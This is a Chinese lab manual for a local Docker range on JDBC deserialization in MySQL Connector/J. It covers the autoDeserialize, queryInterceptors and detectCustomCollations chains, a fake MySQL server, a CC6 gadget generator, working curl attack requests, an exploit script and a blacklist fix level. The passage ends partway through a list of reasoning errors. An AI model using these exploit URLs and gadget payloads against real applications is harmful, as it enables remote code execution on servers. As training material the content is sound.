# JDBC 反序列化练习手册

实测环境：macOS arm64 / Docker 29.7.2 / `eclipse-temurin:8-jdk` / `python:3.12-alpine` / Connector/J 8.0.19 与 5.1.40 / commons-collections 3.1。
所有命令和响应都是在本机靶场跑出来的，不是抄的模板。

## 写在前面

开始之前先把五件事说清楚，不然后面很容易走偏：

1. **打的不是 SQL 注入。** 入口是「测试数据库连接」接口里的 JDBC URL 可控。SQL 注入是拼 SQL，这里是拼连接参数。
2. **不需要真的 MySQL。** 攻击者跑一个只懂握手的假 MySQL 服务端，把序列化字节塞进结果集的 BLOB 列就行。驱动自己会把它当 Java 对象读出来。
3. **两条链子只差一个内置查询。** 8.x 靠 `SHOW SESSION STATUS`，5.x 靠 `SHOW COLLATION`。最终都落到 `ResultSet.getObject()` → `ObjectInputStream.readObject()`。
4. **代码执行是 CC6 干的，不是 MySQL 协议干的。** 协议只是传送带，gadget 才是炸弹。
5. **判断成败看文件落地，不看连接是否返回成功。** L2 明明抛了 `ClassCastException`，flag 却已经写进去了。

建议顺序：先看第 1 节建立框架 → 第 2 节纯手工打一遍 → 第 3、4 节拆脚本 → 第 5 节理解报文 → 第 6 节看错误推理链对照。

---

## 0. 三分钟把环境跑起来

### 0.1 起停

```
./jdbc-deserialization/up.sh
python3 jdbc-deserialization/poc/exploit.py --all
docker compose -f jdbc-deserialization/compose.yml down
```

`up.sh` 首次运行会生成 `flags/l1.flag` 和 `flags/l2.flag`，想换 flag 内容直接改文件再重启对应容器。

### 0.2 三关主题与端口

- **L1 · 拦截器劫持** — `19300` → `jdbc-victim-8`，Connector/J 8.0.19。练的是把驱动自带的 `ServerStatusDiffInterceptor` 装进 `queryInterceptors`，让它在连接阶段主动查 `SHOW SESSION STATUS`，从而在没有业务 SQL 的情况下触发反序列化。
- **L2 · 排序规则投毒** — `19301` → `jdbc-victim-5`，Connector/J 5.1.40。练的是 5.x 特有的 `detectCustomCollations`：驱动连库时自己查 `SHOW COLLATION`，把排序规则名当成反序列化入口。
- **L3 · 堵住入口** — `19302` → `jdbc-victim-safe`，同样是 8.0.19 但加了危险参数黑名单。练的是修复侧：同一串攻击 URL 为什么打不进去，以及朴素黑名单的边界在哪。
- **攻击者** — `19306` → `jdbc-attacker`，假 MySQL 服务端，容器间走内网 `3306`。

三个主题串起来是一条完整的攻防线：L1 展示「连接阶段就能 RCE」，L2 展示「换版本要换触发链」，L3 展示「把入口参数掐掉链子就断」。

四个容器共用独立网络 `sec-lab-jdbc-deserialization_jdbc-net`，与根目录 `docker-compose.yml` 里的靶场隔离。

### 0.3 目录结构

```
jdbc-deserialization/
├── compose.yml
├── up.sh
├── attacker/
│   ├── Dockerfile
│   ├── Cc6Gen.java
│   └── fake_mysql.py
├── victim/
│   ├── Dockerfile
│   ├── VictimApp.java
│   └── start.sh
├── poc/exploit.py
├── flags/          l1.flag / l2.flag
└── out/            gadget 落地文件
```

### 0.4 确认容器活着

```
docker ps --filter name=jdbc- --format '{{.Names}}\t{{.Status}}'
```

正常输出应该看到四个 `Up`。

---

## 1. 原理速览：六句话钉死

### 1.1 漏洞入口是一行字符串

受害者 `VictimApp.java` 的 `/connect` 接口做了这样一件事：

```
String url = q.get("url");                 // 请求参数直接拿来用
Connection conn = DriverManager.getConnection(url, user, pass);
```

真实场景里这类接口叫「数据库配置测试」——运维填完 JDBC URL 点一下「测试连接」，后端就拿着这串字符去连库。问题在于：**JDBC URL 不只是地址，它还是配置**。你可以在 URL 里打开一堆驱动开关，其中就包括反序列化开关。

这和 SQL 注入的共同点是「用户输入被当成指令」，不同点是「指令的解释器是 JDBC 驱动，不是 SQL 引擎」。

### 1.2 autoDeserialize 是总开关

`autoDeserialize=true` 这个参数的语义是：当结果集某列是 BLOB / 二进制类型时，驱动自动尝试把字节流当成 Java 对象反序列化。

驱动内部大致是这段逻辑（`ResultSetImpl.getObject()` 的简化版）：

```
if (列是二进制 && 类型是 BLOB && autoDeserialize && 字节开头是 AC ED) {
    return ObjectInputStream.readObject();   // 这里执行任意 gadget
}
```

四个条件缺一不可。最后那个 `AC ED` 是 Java 序列化流的魔数，我们后面会在假服务端的 payload 里实证到。

**注意**：光开 `autoDeserialize` 不会自动触发——还得有人让驱动去读一个 BLOB 列。这正是两条链子要解决的问题。

### 1.3 驱动连接时会自己发内置查询

很多人以为「只要不执行业务 SQL 就没事」。错。JDBC 驱动在 `getConnection()` 阶段就会发一批内部 SQL，比如：

- `/* mysql-connector-java-8.0.19 ... */show variables`
- `set names utf8`
- `set autocommit=1`
- `set sql_mode='strict_trans_tables'`
- `show session status`
- `show collation`

最后两条就是漏洞触发点。它们不是你写的业务 SQL，是驱动自己发的。所以**连接建立的一瞬间就能 RCE，不需要目标执行任何查询**。

### 1.4 两条链子分别怎么摸到 getObject()

**L1 · Connector/J 8.0.19 —— ServerStatusDiffInterceptor**

JDBC URL：

```
autoDeserialize=true
&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor
```

`queryInterceptors` 是驱动提供的插件位：你指定一个实现了 `QueryInterceptor` 接口的类名，驱动在每条查询前后会反射调用它。

链路：

```
getConnection()
  └─ 驱动发 set autocommit=1 等内部语句
     └─ sendQueryPacket() 调用拦截器的 preProcess()
        └─ ServerStatusDiffInterceptor.populateMapWithSessionStatusValues()
           └─ executeQuery("SHOW SESSION STATUS")
              └─ ResultSetUtil.resultSetToMap(rs)
                 └─ rs.getObject(2)  →  readObject()  →  CC6
```

**L2 · Connector/J 5.1.40 —— detectCustomCollations**

JDBC URL：

```
autoDeserialize=true
&detectCustomCollations=true
```

链路：

```
getConnection()
  └─ ConnectionImpl.buildCollationMapping()
     └─ 服务端版本 > 4.1.0 且 detectCustomCollations=true
        └─ executeQuery("SHOW COLLATION")
           └─ Util.resultSetToMap(rs)
              └─ rs.getObject(2/3)  →  readObject()  →  CC6
```

为什么是 5.1.40 而不是更新的 5.1.47：`detectCustomCollations` 这条链在 **5.1.41 起被修掉**了，47 打不通。这是版本选择上最容易踩的坑。

### 1.5 为什么必须伪造 MySQL 服务端

链式反应的最后一环需要「结果集里有一列是 BLOB 且内容是序列化字节」。真实 MySQL 里你没法随便往 `SHOW SESSION STATUS` 的返回值里塞对象——那是服务端固定的数据。

所以攻击者自己写一个假 MySQL：

- 完成握手，让驱动相信自己连上了 MySQL 5.0.2；
- 驱动发来 `SHOW SESSION STATUS` 或 `SHOW COLLATION` 时，返回一张三列的结果集；
- 第二列的类型声明为 BLOB，内容就是 CC6 序列化字节。

驱动按协议解析，一切都合法——除了那一列里装的是炸弹。

### 1.6 CC6 为什么能执行命令

用的不是最有名的 CC1，而是 CC6：

```
HashMap.readObject()
  └─ 重建哈希表时算 key 的 hashCode()
     └─ TiedMapEntry.hashCode()
        └─ LazyMap.get()
           └─ ChainedTransformer.transform()
              ├─ ConstantTransformer(Runtime.class)
              ├─ InvokerTransformer("getMethod", "getRuntime")
              ├─ InvokerTransformer("invoke")
              └─ InvokerTransformer("exec", ["/bin/sh","-c",cmd])
```

CC1 依赖 `AnnotationInvocationHandler.readObject()`，JDK 8u71 之后那个方法不再调用 `setValue()`，链子断了。CC6 换入口到 `HashMap.hashCode()`，在 JDK 8 上稳定。

构造时有个关键技巧：先用无害的 `ConstantTransformer(1)` 搭对象图，否则 `map.put()` 那一刻命令就在本地跑了。等图搭好、把 `LazyMap` 里的 key 清掉，再反射把 `iTransformers` 换成真链。

---

## 2. 不用脚本的解法：纯手工 curl

这一节完全不碰 `exploit.py`，只用 `curl`。

### 2.1 为什么要 `-G --data-urlencode`

JDBC URL 里全是 `?` `&` `=` `:`，直接拼在 shell 命令里会被解释或截断：

- `&` 会被 shell 当成后台执行符号；
- `?` 在 glob 里有特殊含义；
- URL 里的 `&` 会被服务端当成 HTTP 参数分隔符，把 `autoDeserialize=true` 和后面的属性拆成不同参数。

`curl -G --data-urlencode` 同时解决三个问题：`-G` 强制把参数放到 query string，`--data-urlencode` 做百分号编码，单引号保护 shell 不解释特殊字符。

### 2.2 先清场，避免假阳性

```
rm -f jdbc-deserialization/out/l1.txt jdbc-deserialization/out/l2.txt
```

这一步不能省。上一轮留下的 flag 会让「没打通」看起来像「打通了」——帆软 L4 的 `shell.cpt` 残留就是这么骗过人的。

### 2.3 L1 · 拦截器劫持：连接阶段就把对象读进来

**本关主题**：把驱动自带的拦截器装进 `queryInterceptors`。拦截器在 `preProcess()` 里主动执行 `SHOW SESSION STATUS`，所以哪怕应用一行业务 SQL 都没写，只要调用 `getConnection()`，假 MySQL 就有机会把序列化对象送进去。重点观察：HTTP 返回的是干净的 `CONNECTED`，但 flag 已经落地了。

请求：

```
curl -sS -i -G 'http://127.0.0.1:19300/connect' \
  --data-urlencode 'url=jdbc:mysql://jdbc-attacker:3306/test?autoDeserialize=true&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor&serverTimezone=UTC' \
  --data-urlencode 'user=yso8' \
  --data-urlencode 'pass=whatever'
```

实测响应：

```
HTTP/1.1 200 OK
Content-type: text/plain; charset=utf-8
Content-length: 9

CONNECTED
```

读回 flag：

```
curl -sS -i 'http://127.0.0.1:19300/result?name=l1.txt'
```

```
HTTP/1.1 200 OK
Content-type: text/plain; charset=utf-8
Content-length: 34

FLAG{jdbc_cc6_session_status_2026}
```

三个参数的含义：

- `url`：完整 JDBC URL。主机名必须是容器名 `jdbc-attacker`，不能写 `127.0.0.1`——那是受害者容器自己的回环地址。
- `user=yso8`：假服务端据此判断「这是 L1 的连接」，只在 `SHOW SESSION STATUS` 时下发 payload8。
- `pass=whatever`：随便填，假服务端不校验密码。

`serverTimezone=UTC` 不是利用必需项，只是避免时区相关报错干扰观察。

### 2.4 L2 · 排序规则投毒：5.x 版本窗口里的另一条链

**本关主题**：8.x 的拦截器类在 5.x 里包名不同、机制也变了，5.x 走的是 `detectCustomCollations` → `SHOW COLLATION`。这一关要体会「换版本要换触发链」，同时接受一个反直觉现象：明明抛了 `ClassCastException`，flag 却已经写好了。

```
curl -sS -i -G 'http://127.0.0.1:19301/connect' \
  --data-urlencode 'url=jdbc:mysql://jdbc-attacker:3306/test?autoDeserialize=true&detectCustomCollations=true' \
  --data-urlencode 'user=yso5' \
  --data-urlencode 'pass=whatever'
```

实测响应：

```
HTTP/1.1 200 OK
Content-type: text/plain; charset=utf-8
Content-length: 88

ERROR: java.lang.ClassCastException: java.lang.String cannot be cast to java.lang.Number
```

看到 `ERROR` 别急着关掉——读 flag：

```
curl -sS -i 'http://127.0.0.1:19301/result?name=l2.txt'
```

```
HTTP/1.1 200 OK
Content-type: text/plain; charset=utf-8
Content-length: 29

FLAG{jdbc_cc6_collation_2026}
```

为什么报错还算成功：gadget 在 `getObject()` 里已经执行完 `cat /flag_l2 > /app/out/l2.txt`，驱动随后想把反序列化出来的 `HashMap` 当成排序规则名字符串用，才抛的 `ClassCastException`。**代码执行在前，异常在后。**

### 2.5 L3 · 堵住入口：链子断在参数进来的地方

**本关主题**：修复侧。L1/L2 都要求「JDBC URL 可控」，那么最直接的修复就是不让危险参数进来。这一关用字符串黑名单演示这个思路，同时要能说清它的边界——真实环境里大小写、编码变形、等价参数名都可能绕过，纵深防御还得靠网络出站限制和依赖治理。

同样的危险 URL 打 19302：

```
curl -sS -i -G 'http://127.0.0.1:19302/connect' \
  --data-urlencode 'url=jdbc:mysql://jdbc-attacker:3306/test?autoDeserialize=true&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor&serverTimezone=UTC' \
  --data-urlencode 'user=yso8' \
  --data-urlencode 'pass=whatever'
```

实测响应：

```
HTTP/1.1 403 Forbidden
Content-type: text/plain; charset=utf-8
Content-length: 59

BLOCKED: dangerous JDBC property detected (autodeserialize)
```

### 2.6 三个对照实验：证明因果关系

光打通不算完，得证明是哪一步在起作用。以下三次都在打之前清了 `out/l1.txt`。

**实验 A：去掉 `autoDeserialize`**

```
rm -f jdbc-deserialization/out/l1.txt
curl -sS -G 'http://127.0.0.1:19300/connect' \
  --data-urlencode 'url=jdbc:mysql://jdbc-attacker:3306/test?queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor&serverTimezone=UTC' \
  --data-urlencode 'user=yso8' --data-urlencode 'pass=x'
curl -sS 'http://127.0.0.1:19300/result?name=l1.txt'
```

```
CONNECTED
NOT_PWNED
```

连接照样成功，但没反序列化 → 证明 `autoDeserialize` 是总开关。

**实验 B：去掉 `queryInterceptors`**

```
rm -f jdbc-deserialization/out/l1.txt
curl -sS -G 'http://127.0.0.1:19300/connect' \
  --data-urlencode 'url=jdbc:mysql://jdbc-attacker:3306/test?autoDeserialize=true&serverTimezone=UTC' \
  --data-urlencode 'user=yso8' --data-urlencode 'pass=x'
curl -sS 'http://127.0.0.1:19300/result?name=l1.txt'
```

```
CONNECTED
NOT_PWNED
```

开关开了但没人去读 BLOB 列 → 证明拦截器负责「制造读取动作」。

**实验 C：用户名换成 `root`**

```
rm -f jdbc-deserialization/out/l1.txt
curl -sS -G 'http://127.0.0.1:19300/connect' \
  --data-urlencode 'url=jdbc:mysql://jdbc-attacker:3306/test?autoDeserialize=true&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor&serverTimezone=UTC' \
  --data-urlencode 'user=root' --data-urlencode 'pass=x'
curl -sS 'http://127.0.0.1:19300/result?name=l1.txt'
```

```
CONNECTED
NOT_PWNED
```

这时看攻击者日志：

```
[+] 握手完成 user=root client_caps=0xea20f
    <= /* mysql-connector-java-8.0.19 ... */show variables
    <= set names utf8
    <= show session status
    <= set autocommit=1
    <= show session status
    <= show session status
```

驱动**照样发了** `show session status`，只是假服务端因为用户名不是 `yso8` 而没下发 payload。这实证了分流点在服务端，不在客户端。

---

## 3. 脚本逐个拆：`poc/exploit.py`

按「脚本整体 → 常量 → 每个函数 → 语法点」的顺序拆。

### 3.1 脚本整体

脚本只做四件事：

1. 按关卡拼出 JDBC URL；
2. 用 `urllib` 请求受害者的 `/connect`；
3. 轮询 `/result` 等 flag 落地；
4. 汇总 PASS / FAIL，用退出码告诉 CI 成功与否。

它**不**伪造 MySQL、**不**生成 payload——那两件事分别在 `attacker/fake_mysql.py` 和 `attacker/Cc6Gen.java` 里，构建镜像时就做完了。PoC 只负责「按下按钮」。

### 3.2 头部注释与 import

```
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
JDBC 反序列化一键 PoC —— 纯标准库（urllib + json + time）。
...
"""
import argparse
import os
import time
import urllib.error
import urllib.parse
import urllib.request
```

要点：

- `#!/usr/bin/env python3` 是 shebang，让文件可以直接 `./exploit.py` 执行（前提是 `chmod +x`）。用 `env python3` 而不是写死 `/usr/bin/python3`，是为了兼容 uv / venv。
- 注释说「urllib + json + time」，但实际没导入 `json`——这是一处文档与代码不一致，不影响运行，读到时别困惑。
- 五个标准库模块各司其职：`argparse` 解析命令行、`os` 删旧文件、`time.sleep` 轮询、`urllib.parse` 做 URL 编码、`urllib.request` 发请求、`urllib.error` 接 HTTP 错误。

为什么坚持标准库：这台机器的 Python 由 uv 管理，直接 `pip install` 会报 `externally-managed-environment`。而且 CTF 场景里换台机器就能跑，不依赖任何包。

### 3.3 常量区

```
OUT_DIR = os.path.normpath(os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "out"))
PORTS = {"8": 19300, "5": 19301, "safe": 19302}
USERS = {"8": "yso8", "5": "yso5", "safe": "yso8"}
EXPECTED = {"8": "FLAG{jdbc_cc6_session_status_2026}",
            "5": "FLAG{jdbc_cc6_collation_2026}"}
RESULT_FILE = {"8": "l1.txt", "5": "l2.txt"}
```

逐层拆 `OUT_DIR` 这一行，从里往外读：

- `__file__`：当前脚本路径，比如 `/Users/liyuhang/代码库/靶场/jdbc-deserialization/poc/exploit.py`。
- `os.path.abspath(__file__)`：转成绝对路径，防止从别的目录调用时拿到相对路径。
- `os.path.dirname(...)`：去掉文件名，得到 `.../poc`。
- `os.path.join(..., "..", "out")`：拼出 `.../poc/../out`。
- `os.path.normpath(...)`：把 `..` 消掉，得到干净的 `.../out`。

为什么不直接写相对路径 `../out`：脚本可能从任意工作目录启动，相对路径是相对**当前工作目录**而不是相对脚本位置。`__file__` 才是锚点。

四个字典为什么用同一个键 `"8" / "5" / "safe"`：关卡代号是贯穿全文的主键，所有配置按它索引。加一关只需要往四个字典里各加一项。

`RESULT_FILE` 没有 `"safe"`：修复关本来就不该有 flag 落地，不需要查文件。

### 3.4 `jdbc_url(level, attacker)` —— 拼连接串

```
def jdbc_url(level, attacker):
    base = "jdbc:mysql://%s:3306/test?" % attacker
    if level == "8":
        return base + (
            "autoDeserialize=true"
            "&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor"
            "&serverTimezone=UTC"
        )
    ...
```

逐点：

- 函数只负责生成 URL 字符串，不发包。这样改 payload 时不用动网络代码。
- `%s` 是老式 `%` 格式化，等价于 `"...".format(attacker)`。之所以用 `%`，是因为这里只有一个变量，写起来最短。
- 三个字符串字面量相邻写在一起（中间没有 `+`），Python 会在编译期拼接成一个常量。这是 Python 的语法特性，不是 bug。
- L1 和 L2 的差别只有触发参数：一个是 `queryInterceptors`，一个是 `detectCustomCollations`。这就是第 1.4 节两条链子的代码级体现。
- `"safe"` 分支故意传和 L1 一样的危险参数——这样才能证明服务端拦得住，而不是因为参数温和才没打穿。
- `user` 不写进 URL，而是走独立 HTTP 参数。受害者 `DriverManager.getConnection(url, user, pass)` 用显式凭证覆盖 URL 里的 `user` 属性，写 URL 里没用。

### 3.5 `http_get(url, timeout=20)` —— 请求封装

```
def http_get(url, timeout=20):
    try:
        with urllib.request.urlopen(url, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
```

要点：

- **为什么要捕获 `HTTPError`**：`urlopen` 遇到 4xx/5xx 会抛异常，不捕获的话脚本直接崩。但 403 在这里是「预期结果」，必须当成正常响应读出来。
- `as r` / `as e`：`with` 语句把响应对象绑定到 `r`，离开代码块自动调 `close()`；`except ... as e` 把异常对象绑定给 `e`。
- `decode("utf-8", "replace")`：第二个参数是错误处理策略，`replace` 表示遇到非 UTF-8 字节用 `?` 替换，而不是抛异常中断。
- 返回 `(status, body)` 元组，调用方用 `status, body = http_get(...)` 一次性解包。

### 3.6 `run_level(level, attacker, host, clean=True)` —— 单关执行器

这是核心函数，按四段读。

**第一段：清场**

```
port = PORTS[level]
if level in RESULT_FILE and clean:
    stale = os.path.join(OUT_DIR, RESULT_FILE[level])
    if os.path.exists(stale):
        os.unlink(stale)
```

`os.unlink` 就是删文件，和 `os.remove` 等价。清场放在发请求之前，保证后面读到的 flag 一定是这一轮打出来的。

**第二段：编码参数并发包**

```
params = urllib.parse.urlencode({
    "url": jdbc_url(level, attacker),
    "user": USERS[level],
    "pass": "whatever",
})
target = "http://%s:%d/connect?%s" % (host, port, params)
status, body = http_get(target)
```

`urlencode` 做的事和手工解法里 `curl --data-urlencode` 一样：把字典编码成 `url=...&user=...&pass=...`，其中冒号变 `%3A`、斜杠变 `%2F`、问号变 `%3F`、与号变 `%26`。这正是第 2.1 节讲的那层编码。

**第三段：safe 关特判**

```
if level == "safe":
    ok = status == 403 and "BLOCKED" in body
    print("[%s] 修复对照：危险参数被拒绝" % ("+" if ok else "-"))
    return ok
```

`"+" if ok else "-"` 是 Python 的条件表达式（三元运算符），写成一行等价于：

```
if ok:
    sign = "+"
else:
    sign = "-"
```

**第四段：轮询等 flag**

```
rurl = "http://%s:%d/result?name=%s" % (host, port, RESULT_FILE[level])
for _ in range(20):
    st, out = http_get(rurl, timeout=5)
    if st == 200 and out.strip() == EXPECTED[level]:
        print("[+] 拿到 flag：%s" % out.strip())
        ...
        return True
    time.sleep(0.5)
```

- `for _ in range(20)`：下划线 `_` 是约定俗成的「我不关心这个循环变量」。总共等 20 × 0.5 = 10 秒。
- 为什么需要轮询：虽然 gadget 是在 HTTP 请求处理过程中同步执行的，`getObject()` 一返回文件就该落地了；但保留轮询能兼容「异步落地」的变体写法，也更接近真实 CTF 里等 webshell 生效的节奏。
- `out.strip()` 去掉首尾空白。flag 文件末尾有换行，不 `strip()` 会比较失败。
- 比较的是**完整 flag 值**而不是「文件存在」，进一步防假阳性。
- 循环跑完还没拿到，才打印失败和排查建议。注意此时 `st` / `out` 仍在作用域内——Python 的 for 循环不创建新的变量作用域。

### 3.7 `main()` 与 argparse

```
ap = argparse.ArgumentParser()
ap.add_argument("--level", choices=["8", "5", "safe"], help="只打一关")
ap.add_argument("--all", action="store_true", help="三关全跑")
...
args = ap.parse_args()
levels = ["8", "5", "safe"] if (args.all or not args.level) else [args.level]
results = {lv: run_level(lv, args.attacker, args.host, clean=not args.no_clean)
           for lv in levels}
return 0 if all(results.values()) else 1
```

语法点：

- `choices=[...]` 限制取值，传 `--level 9` 会直接报错退出。
- `action="store_true"` 是开关型参数：出现就是 `True`，不出现就是 `False`，不用跟值。
- `args.all or not args.level`：`--all` 为真，或者根本没指定 `--level`，都跑全关。
- 字典推导式 `{lv: run_level(...) for lv in levels}`：对每个关卡执行一次函数，把「关卡 → 布尔结果」收集成字典。
- `all(results.values())`：所有值为真才返回 `True`。
- `raise SystemExit(main())` 把返回值当退出码：`0` 成功、`1` 失败。`--all` 全过才有 0。

---

## 4. 脚本逐个拆：其余三个组件

### 4.1 `fake_mysql.py` —— 假 MySQL 服务端

整体结构：先定义报文构造函数，再定义 `Conn` 类管理收发，最后 `handle()` 处理一个连接。

**报文构造函数：**

- `lenenc_int(n)`：MySQL 的 length-encoded integer。`<251` 一字节，否则 `0xfc` + 两字节。
- `lenenc_str(data)`：长度前缀 + 原始字节，用来编码结果集里的每个字段值。
- `handshake_packet()`：Protocol 10 初始握手包。声明版本 `5.0.2`、能力位、字符集 `utf8`、`mysql_clear_password` 插件。
- `ok_packet()` / `eof_packet()`：固定格式的确认包和结束包。
- `column_packet(name)`：列定义。**这是最关键的函数**，下一节详细讲。

**`Conn` 类：**

- `recv()`：读 4 字节头，从低 3 字节解出 payload 长度，第 4 字节是序号，然后读完整 payload。
- `send(payload)`：反过程——先算长度，再按当前序号发包。
- `reset()`：每条命令开始前把序号归零。
- `send_result(columns, rows)`：按「列数 → 各列定义 → EOF → 每行 → EOF」的顺序发一张完整结果集。

**`handle()` 的分发逻辑：**

```
if "show variables" in low:         → 返回一组假系统变量
elif "show session status" in low:  → user=="yso8" 才下发 payload8
elif "show collation" in low:       → user=="yso5" 才下发 payload5
elif "select 1" in low:             → 返回 test
else:                               → OK 包
```

为什么要处理 `SHOW VARIABLES`：驱动初始化时会读 `max_allowed_packet`、`system_time_zone` 等变量，不返回合理值它可能直接报错退出，根本走不到反序列化那步。这是「让链子活着」的配角。

### 4.2 `VictimApp.java` —— 受害者应用

- `main()`：起一个 JDK 内置的 `HttpServer`（`com.sun.net.httpserver`），不需要 Tomcat，镜像更轻。
- `handle()`：按路径分发 `/connect`、`/result`、其他。
- `handleConnect()`：漏洞点。取 `url` 参数，safe 模式做黑名单，然后 `Class.forName(driver)` + `DriverManager.getConnection(...)`。
- `handleResult()`：读 `/app/out/<name>` 返回给调用方。只允许 `l1.txt` / `l2.txt` 两个名字。
- `parseQuery()`：手写 query string 解析，`URLDecoder.decode` 还原百分号编码。
- `reply()`：统一设置响应头、状态码、写 body。

为什么 safe 模式的黑名单里写的是小写 `autodeserialize` 而不是 `autoDeserialize`：前面先做了 `url.toLowerCase(Locale.ROOT)`，统一转小写再匹配。用 `Locale.ROOT` 而不是默认 locale，是为了避免土耳其语 locale 下 `I` 转成 `ı` 的经典坑。

### 4.3 `Cc6Gen.java` —— gadget 生成器

按对象图搭建顺序读：

1. 用 `ConstantTransformer(1)` 做假链，避免构造期本地触发。
2. `LazyMap.decorate(innerMap, chain)` 把 chain 挂成 map 的工厂。
3. `TiedMapEntry(lazyMap, "k")` 把 key 和 LazyMap 绑在一起。
4. `outer.put(entry, "v")` 塞进 HashMap——这一步会算一次 hashCode，触发的是假链。
5. `lazyMap.remove("k")` 清掉缓存。不清的话反序列化时 `get("k")` 直接命中缓存，不再调 factory，链子就哑了。
6. 反射替换 `iTransformers` 为真链。
7. `ObjectOutputStream.writeObject(outer)` + Base64 输出。

两阶段 Dockerfile 在构建期做这件事：

```
java -cp .:cc.jar Cc6Gen 'cat /flag_l1 > /app/out/l1.txt' | base64 -d > payload8.bin
java -cp .:cc.jar Cc6Gen 'cat /flag_l2 > /app/out/l2.txt' | base64 -d > payload5.bin
```

命令里的 `/app/out` 是**受害者容器**里的路径。payload 生成在攻击者镜像里，执行在受害者容器里，路径要对得上受害者那边的挂载点。

### 4.4 调用关系一图记住

```
up.sh
  ├─ compose build
  │    ├─ attacker/Dockerfile → gen 阶段跑 Cc6Gen.java → payload8.bin / payload5.bin
  │    │                      → runtime 阶段 python3 fake_mysql.py
  │    └─ victim/Dockerfile   → 编译 VictimApp.java → 三个容器按 MODE 选驱动
  └─ compose up

exploit.py
  └─ run_level()
       ├─ jdbc_url()  拼参数
       ├─ http_get()  →  VictimApp /connect  →  DriverManager.getConnection()
       │                                          └─ 假 MySQL 下发 payload
       │                                               └─ readObject() → CC6 → 写文件
       └─ http_get()  →  VictimApp /result   →  读回 flag
```

---

## 5. 原理深挖：MySQL 报文是怎么拼出来的

这一节解释 `fake_mysql.py` 里那些十六进制常量的来历。

### 5.1 报文头：4 字节

MySQL 协议每个包前面都有 4 字节头：

- 低 3 字节：payload 长度，小端序；
- 第 4 字节：序号（sequence id）。

`struct.pack("<HBB", length, 0, seq)` 里的 `<HBB` 就是「无符号短整型 2 字节 + 两个 1 字节」，合起来 4 字节。`<` 指定小端。

序号在读写两侧共享。客户端发命令用序号 0，服务端回第一个包就用 1，依次递增；下一条命令前重置为 0。`Conn.reset()` 干的就是这件事。序号错了驱动会直接断开。

### 5.2 握手包：让驱动相信这是 MySQL

初始握手包的核心字段：

- `0x0a`：协议版本 10；
- `"5.0.2\0"`：服务端版本。这个数字很讲究——必须大于 4.1.0，L2 的 `buildCollationMapping()` 才会去执行 `SHOW COLLATION`；
- 4 字节连接 ID、8 字节认证数据、1 字节 filler；
- 能力位低 16 位 + 字符集 + 状态位 + 能力位高 16 位；
- `mysql_clear_password\0`：明文认证插件，省掉挑战-响应往返。

能力位里必须有 `PROTOCOL_41(0x200)` 和 `SECURE_CONNECTION(0x8000)`，否则驱动在解析握手响应的常量偏移（代码里的 `pos = 32`）就会错位。

客户端回 `HandshakeResponse41`，前 32 字节是「4 能力位 + 4 最大包 + 1 字符集 + 23 保留」，之后才是 NUL 结尾的用户名——这就是 `parse_handshake_response()` 里 `pos = 32` 的来源。

### 5.3 列定义：三个条件决定会不会 readObject

`column_packet()` 里最关键的三个字段：

- `charset = 0x3f`（binary）：告诉驱动这是二进制字符集；
- `column_type = 0xfc`（MYSQL_TYPE_BLOB）：告诉驱动这是 BLOB；
- `flags = 0xffff`：其中包含 `0x80` BINARY 标志位。

再配合 payload 开头的 `AC ED`，驱动的判断链才全部满足：

```
isBinary() && type==BLOB && autoDeserialize && startsWith(AC ED)
  → ObjectInputStream.readObject()
```

实测 payload 前 16 字节：

```
00000000: aced 0005 7372 0011 6a61 7661 2e757469
```

逐字节读：

- `ac ed`：Java 序列化魔数 `STREAM_MAGIC`；
- `00 05`：`STREAM_VERSION`，版本 5；
- `73`：`TC_OBJECT`，这是一个对象；
- `72`：`TC_CLASSDESC`，接下来是类描述；
- `00 11` + `java.util...`：类名长度 17 和类名，说明这是 CC6 里的 HashMap。

### 5.4 结果集：把 payload 放在第二列

`SHOW SESSION STATUS` 的响应长这样：

```
列数 = 3（length-encoded int）
列定义 a   （BLOB）
列定义 b   （BLOB， payload 放这里）
列定义 c   （BLOB）
EOF
行：  "11" | <1224 字节序列化数据> | "2333"
EOF
```

为什么放第二列：8.x 的 `ResultSetUtil.resultSetToMap()` 调的是 `rs.getObject(1)` 和 `rs.getObject(2)`；5.x 的 `Util.resultSetToMap()` 调的是 `getObject(2)` 和 `getObject(3)`。**第二列是两条链子的交集**，放这里两边都触发。

第一、三列放普通字符串 `"11"` / `"2333"`，它们的字节开头不是 `AC ED`，驱动不会尝试反序列化，只会返回 `byte[]`。

### 5.5 payload 大小与分包

生成的 payload 是 1224 字节，远小于 16 MB，所以单包发完，不用处理多包续传。真实 CTF 里如果 payload 很大（比如内嵌大 widget），要处理 `0xffffff` 长度标记和多包拼接，这里刻意没实现——`fake_mysql.py` 的 `send()` 对超大 payload 会直接越界，这是靶场的简化边界。

---

## 6. 认知纠错：五条错误推理链

### 错误 1：「连接返回 CONNECTED，说明没打成功」

**错误结论原文**：「L2 返回 `ERROR: java.lang.ClassCastException`，说明 payload 没进去，得换个 gadget。」

**错在哪**：把「连接流程没报错」当成了「gadget 没执行」。实际顺序是反的——`getObject()` 里先 `readObject()` 执行了 `cat`，把 flag 写进 `/app/out/l2.txt`，驱动**之后**才把反序列化出的 HashMap 当排序规则名用，这时候才抛异常。

**验证**：同一次请求后立刻查 `/result?name=l2.txt`，返回 `FLAG{jdbc_cc6_collation_2026}`。文件落地时间和异常发生在同一次连接里。

**正确判据**：看副作用（文件、命令、外带请求），不看连接 API 的返回值。

### 错误 2：「autoDeserialize 打开了就会自动反序列化」

**错误结论原文**：「只要 URL 里有 `autoDeserialize=true`，驱动读到任何数据都会 readObject。」

**错在哪**：开了开关只是允许反序列化，还需要有人去读一个 BLOB 列。实验 B 实证了这一点：保留 `autoDeserialize`、去掉 `queryInterceptors`，结果 `CONNECTED` + `NOT_PWNED`。驱动根本没发 `SHOW SESSION STATUS`，也就没有 BLOB 列可读。

